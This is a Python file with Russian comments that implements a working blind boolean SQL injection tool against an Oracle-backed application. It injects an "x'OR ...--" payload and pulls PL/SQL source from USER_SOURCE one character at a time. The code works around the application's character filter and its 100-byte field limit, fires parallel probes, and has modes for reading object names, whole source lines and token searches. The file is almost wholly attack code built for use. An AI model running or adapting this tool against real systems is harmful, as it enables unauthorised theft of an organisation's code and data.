"""Чтение исходников приложения из USER_SOURCE через булев канал.

Что выяснено о канале (проверено пробами):
  * TEXT не виден в контексте запроса приложения — такого столбца в его FROM
    нет (ORA-00904). Содержимое достаётся только скалярным подзапросом.
  * TEXT имеет тип LONG: MIN(TEXT) даёт ORA-00997, а SUBSTR(TEXT,pos,len)
    с явной длиной возвращает NULL — читать можно только двухаргументной
    формой SUBSTR(TEXT,pos).
  * ROWNUM в скалярном подзапросе не работает: оптимизатор переписывает
    предикат, и подзапрос возвращает пусто (проверено на строках 20 и 134).
    Прежние «номера строк» из scan/scan_rows — артефакт этого, реальных
    адресов они не давали.
  * Фильтр приложения вырезает «% < > & # $ @ ?», поэтому условие вида
    «LENGTH(x)>=N» всегда ложно. Направление в оракуле задаёт только
    BETWEEN — с ним двоичный поиск сходится к точному значению.
  * Лимит поля — 100 байт на payload, то есть условие укладывается в 93
    символа. Проба «ASCII(SUBSTR(...)) BETWEEN lo AND hi» стоит 36 символов
    вместе с обвязкой, значит адрес должен быть не длиннее 57 символов.

Отсюда два рабочих адреса:
  * «SELECT TEXT FROM USER_SOURCE WHERE LINE=n» — 49 символов, помещается
    всегда, но строка LINE повторяется у разных объектов: подзапрос вернёт
    несколько строк (ORA-01427), поэтому адрес годится только там, где
    значение LINE уникально;
  * «SELECT TEXT FROM USER_SOURCE WHERE NAME='объект' AND LINE=n» — 65
    символов, уникален всегда, но на восемь символов длиннее лимита пробы
    с BETWEEN. Длина такой строки измеряется (проба LENGTH короче), а
    содержимое — нет.
"""
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from inventory import fits  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

RATE = 600.0
inventory.GATE.rate = RATE

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

STATS = {'probes': 0, 'errors': 0, 'time': 0.0}


def truth(cond, attempts=2):
    """True/False по условию внешнего запроса приложения."""
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B): %s' % (len(value), cond))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=20)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def between(inner, lo, hi):
    """Истинно ли inner BETWEEN lo AND hi."""
    cond = '(%s) BETWEEN %d AND %d' % (inner, lo, hi)
    if not fits(cond):
        raise ValueError('условие не помещается в лимит поля: %s' % cond)
    return truth(cond)


def length_of(base, maxlen=300):
    """Длина текста скалярного выражения base."""
    lo, hi = 0, maxlen
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth('LENGTH(%s) BETWEEN %d AND %d' % (base, lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    inventory.GATE.wait()
    if not truth('LENGTH(%s) BETWEEN %d AND %d' % (base, lo, lo)):
        raise RuntimeError('длина не подтверждена')
    return lo


def char_code(base, pos, lo=32, hi=126):
    """Код символа в позиции pos (None — за концом строки)."""
    cond = 'ASCII(SUBSTR(%s,%d)) BETWEEN %%d AND %%d' % (base, pos)
    if not fits(cond % (lo, hi)):
        return None
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth(cond % (lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    inventory.GATE.wait()
    if not truth('ASCII(SUBSTR(%s,%d)) = %d' % (base, pos, lo)):
        return None
    return lo


def char_extended(base, pos):
    """Код символа в позиции pos вне ASCII (кириллица и выше)."""
    cond = 'ASCII(SUBSTR(%s,%d)) BETWEEN %%d AND %%d' % (base, pos)
    if not fits(cond % (127, 65535)):
        return None
    lo, hi = 127, 65535
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth(cond % (lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    inventory.GATE.wait()
    if not truth('ASCII(SUBSTR(%s,%d)) = %d' % (base, pos, lo)):
        return None
    return lo


def read(base, maxlen=300):
    """Текст скалярного выражения base."""
    length = min(length_of(base), maxlen)
    if length <= 0:
        return ''
    chars = {}
    for pos in range(1, length + 1):
        code = char_code(base, pos)
        if code is None:
            code = char_extended(base, pos)
        if code is None:
            break
        chars[pos] = chr(code)
    return ''.join(chars.get(p, '') for p in range(1, length + 1))


def read_eq(base, maxlen=300, workers=64, known=None):
    """Текст скалярного выражения base пробой равенства.

    Проба «ASCII(SUBSTR(...)) BETWEEN lo AND hi» стоит 36 символов обвязки и
    влезает только при адресе короче 57 символов; пара (объект, номер
    строки) даёт адрес в 65 символов — на десять длиннее. Проба равенства
    стоит 21 символ и влезает, но не задаёт направление поиска, поэтому код
    символа перебирается напрямую.

    Каждый запрос приложения читает представление USER_SOURCE целиком, поэтому
    узкое место — база, а не сеть: важно уложиться в две параллельные волны на
    позицию. Сначала проверяются коды, уже встречавшиеся в строке, — обычно
    хватает одной волны.
    """
    length = min(length_of(base), maxlen)
    if length <= 0:
        return ''

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (base, pos, code)
        if not fits(cond):
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond, attempts=2) else None
        except Exception:  # noqa: BLE001 — сеть отвечает по-разному
            return None

    def wave(pos, codes, pool):
        hits = [c for c in pool.map(lambda code: probe(pos, code), codes)
                if c is not None]
        return hits[0] if hits else None

    chars = {}
    seen = list(known or [])
    counter = {}
    last = None
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos in range(1, length + 1):
            # сначала пробуются символы, уже встречавшиеся в строке: база
            # отвечает на каждый запрос медленно, поэтому важно угадать за
            # одну волну, а не перебирать весь диапазон кодов.
            ranked = sorted(counter, key=lambda c: -counter[c])
            shortlist = ([last] if last is not None else []) + \
                [c for c in COMMON if c not in seen][:6] + \
                [c for c in ranked if c not in seen][:4]
            shortlist = [c for c in dict.fromkeys(shortlist)][:8]
            code = wave(pos, shortlist, pool) if shortlist else None
            if code is None and seen:
                code = wave(pos, [c for c in seen if c not in shortlist], pool)
            if code is None:
                code = wave(pos, [c for c in range(0, 256) if c not in seen], pool)
            if code is None:
                # волна могла промахнуться из-за сбоя сети: повтор полным набором
                code = wave(pos, list(range(0, 256)), pool)
            if code is None:
                break
            chars[pos] = chr(code)
            counter[code] = counter.get(code, 0) + 1
            last = code
            if code not in seen:
                seen.append(code)
    return ''.join(chars.get(p, '') for p in range(1, length + 1))


# Порядок кодов по частоте в исходнике PL/SQL: база держит около восьми
# параллельных запросов, поэтому короткая волна даёт символ почти всегда,
# а широкая нужна лишь для редких знаков. Перевод строки стоит первым:
# им заканчивается каждая строка исходника, поэтому проба на нём идёт
# первой волной, а не в общем переборе кодов.
COMMON = [
    10, 32, 101, 97, 116, 105, 110, 115,   # перевод строки, пробел, e a t i n s
    114, 111, 108, 100, 99, 117, 109, 112,  # r o l d c u m p
    103, 95, 44, 40, 41, 46, 39, 58,        # g _ , ( ) . ' :
    61, 45, 62, 124, 43, 42, 59, 33,        # = - > | + * ; !
    60, 47, 37, 35, 36, 64, 38, 94, 126,    # < / % # $ @ & ^ ~
    91, 93, 123, 125, 34, 9, 13,            # [ ] { } " таб, возврат каретки
]


def read_line_fast(base, cap=120, workers=48, known=None):
    """Строка исходника целиком — параллельно по позициям.

    Позиции независимы: код символа на позиции не зависит от найденных
    слева, поэтому все позиции опрашиваются одновременно. Каждая позиция
    получает блок кандидатов по восемь кодов; если ни один не подошёл,
    берётся следующий блок. Перевод строки завершает строку.
    """
    order = list(COMMON) + [c for c in (known or []) if c not in COMMON] + \
        list(range(0, 256))
    order = list(dict.fromkeys(order))

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (base, pos, code)
        if not fits(cond):
            return None
        inventory.GATE.wait()
        STATS['probes'] += 1
        try:
            return code if truth(cond, attempts=2) else None
        except Exception:  # noqa: BLE001 — сеть отвечает по-разному
            STATS['errors'] += 1
            return None

    chars = {}
    pending = list(range(1, cap + 1))
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for start in range(0, len(order), 8):
            chunk = order[start:start + 8]
            if not pending:
                break
            tasks = [(pos, code) for pos in pending for code in chunk]
            results = list(pool.map(lambda t: probe(*t), tasks))
            found = {}
            for (pos, code), res in zip(tasks, results):
                if res is not None and pos not in found:
                    found[pos] = res
            rest = []
            for pos in pending:
                code = found.get(pos)
                if code is None:
                    rest.append(pos)
                else:
                    chars[pos] = code
                    if code == 10:
                        for later in range(pos + 1, cap + 1):
                            chars[later] = None
                        rest = [p for p in rest if p < pos]
                        break
            pending = rest
    return ''.join(chr(chars[p]) for p in range(1, cap + 1)
                   if chars.get(p) is not None)


def read_line(base, cap=100, workers=16, known=None):
    """Строка исходника целиком — до символа конца строки.

    Отдельный замер длины не нужен: каждая строка исходника заканчивается
    переводом строки, а перевод строки стоит первым в списке частых кодов.
    """
    chars = {}
    seen = list(known or [])
    counter = {}
    last = None

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (base, pos, code)
        if not fits(cond):
            return None
        inventory.GATE.wait()
        STATS['probes'] += 1
        try:
            return code if truth(cond, attempts=2) else None
        except Exception:  # noqa: BLE001 — сеть отвечает по-разному
            STATS['errors'] += 1
            return None

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos in range(1, cap + 1):
            ranked = sorted(counter, key=lambda c: -counter[c])
            # порядок проб: последний найденный символ, затем частые коды,
            # затем уже встречавшиеся, затем весь диапазон. Волны идут
            # блоками по восемь кодов: каждый блок — одна параллельная
            # волна приложения, а не перебор всех кодов сразу.
            order = ([last] if last is not None else []) + \
                COMMON + [c for c in ranked] + \
                [c for c in seen if c not in COMMON] + \
                [c for c in range(0, 256) if c not in COMMON and c not in seen]
            order = list(dict.fromkeys(order))
            code = None
            for start in range(0, len(order), 8):
                chunk = order[start:start + 8]
                hits = [c for c in pool.map(lambda c: probe(pos, c), chunk)
                        if c is not None]
                if hits:
                    code = hits[0]
                    break
            if code is None:
                break
            if code == 10:
                break
            chars[pos] = chr(code)
            counter[code] = counter.get(code, 0) + 1
            last = code
            if code not in seen:
                seen.append(code)
    return ''.join(chars.get(p, '') for p in range(1, cap + 1))


def line_base(line):
    """Адрес строки исходника по номеру LINE (уникален не всегда)."""
    return '(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d)' % line


def obj_base(name, line):
    """Адрес строки исходника по паре (объект, номер строки)."""
    return "(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)" % (name, line)


def name_base(line):
    """Имя объекта, у которого есть строка с номером LINE."""
    return '(SELECT MIN(NAME) FROM USER_SOURCE WHERE LINE=%d)' % line


def count_line(line):
    """Сколько объектов имеют строку с номером LINE."""
    inner = '(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d)' % line
    lo, hi = 0, 200
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if between(inner, lo, mid):
            hi = mid
        else:
            lo = mid + 1
    return lo


def line_is_unique(line):
    """Ровно один объект имеет строку с номером LINE (один запрос)."""
    cond = "(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d) BETWEEN 1 AND 1" % line
    if not fits(cond):
        raise ValueError('условие не помещается в лимит поля: %s' % cond)
    return truth(cond)


def line_has_token(line, token):
    """Есть ли строка с номером LINE, содержащая токен (один запрос).

    EXISTS возвращает истину прямо, в отличие от счётчика, которому нужен
    ещё и BETWEEN: на восемь-десять символов, которых не хватает на длинный
    предикат. Над колонкой LONG функции INSTR работают только через
    SUBSTR(TEXT,1) — двухаргументная форма отдаёт текст целиком,
    трёхаргументная возвращает NULL.
    """
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(SUBSTR(TEXT,1),'%s')!=0)" % (line, token))
    if not fits(cond):
        raise ValueError('условие не помещается в лимит поля: %s' % cond)
    return truth(cond)


def obj_has_token(name, line, token):
    """Содержит ли строка (объект, номер) токен (один запрос).

    Над колонкой LONG функции INSTR не работают напрямую — только через
    SUBSTR(TEXT,1): двухаргументная форма отдаёт текст целиком, трёхаргументная
    возвращает NULL.
    """
    cond = "INSTR(SUBSTR(%s,1),'%s')!=0" % (obj_base(name, line), token)
    if not fits(cond):
        raise ValueError('условие не помещается в лимит поля: %s' % cond)
    return truth(cond)


def unique_lines(first, last, workers=24):
    """Номера LINE, встречающиеся ровно один раз."""
    def one(line):
        inventory.GATE.wait()
        try:
            return line if line_is_unique(line) else None
        except Exception:  # noqa: BLE001 — сеть отвечает по-разному
            return None

    hits = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for res in pool.map(one, range(first, last + 1)):
            if res:
                hits.append(res)
    return hits


def name_of(line):
    """Имя объекта, у которого есть строка с номером line."""
    return read(name_base(line), maxlen=40)


def text_of_line(line):
    """Текст строки с номером line (адрес требует уникальности LINE)."""
    return read(line_base(line), maxlen=300)


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else 'name'
    if mode == 'name':
        print('%r' % name_of(int(sys.argv[2])))
    elif mode == 'count':
        print(count_line(int(sys.argv[2])))
    elif mode == 'src':
        print('%r' % text_of_line(int(sys.argv[2])))
    elif mode == 'objlen':
        name, line = sys.argv[2], int(sys.argv[3])
        print(length_of(obj_base(name, line)))
    elif mode == 'objsrc':
        name, line = sys.argv[2], int(sys.argv[3])
        print('%r' % read_eq(obj_base(name, line)))
    elif mode == 'objlens':
        name = sys.argv[2]
        first, last = int(sys.argv[3]), int(sys.argv[4])

        def one(line):
            inventory.GATE.wait()
            try:
                return line, length_of(obj_base(name, line))
            except Exception:  # noqa: BLE001 — сеть отвечает по-разному
                return line, None

        with ThreadPoolExecutor(max_workers=24) as pool:
            for line, length in pool.map(one, range(first, last + 1)):
                print('%d\t%s' % (line, length), flush=True)
    elif mode == 'objblock':
        name = sys.argv[2]
        first, last = int(sys.argv[3]), int(sys.argv[4])
        shared = list(COMMON)

        def one(line):
            try:
                return line, read_line_fast(obj_base(name, line), known=shared)
            except Exception:  # noqa: BLE001 — сеть отвечает по-разному
                return line, None

        with ThreadPoolExecutor(max_workers=6) as pool:
            for line, text in pool.map(one, range(first, last + 1)):
                print('%d\t%r' % (line, text), flush=True)
                for code in set(ord(c) for c in (text or '')):
                    if code not in shared:
                        shared.append(code)
    elif mode == 'unique':
        first, last = int(sys.argv[2]), int(sys.argv[3])
        for line in unique_lines(first, last):
            print(line, flush=True)
    elif mode == 'grep':
        token = sys.argv[2]
        first, last = int(sys.argv[3]), int(sys.argv[4])
        name = sys.argv[5] if len(sys.argv) > 5 else None

        def one(line):
            inventory.GATE.wait()
            try:
                if name:
                    hit = obj_has_token(name, line, token)
                else:
                    hit = line_has_token(line, token)
                return line if hit else None
            except Exception:  # noqa: BLE001 — сеть отвечает по-разному
                return None

        with ThreadPoolExecutor(max_workers=8) as pool:
            for res in pool.map(one, range(first, last + 1)):
                if res:
                    print(res, flush=True)
    else:
        print('неизвестный режим: %s' % mode)


if __name__ == '__main__':
    main()
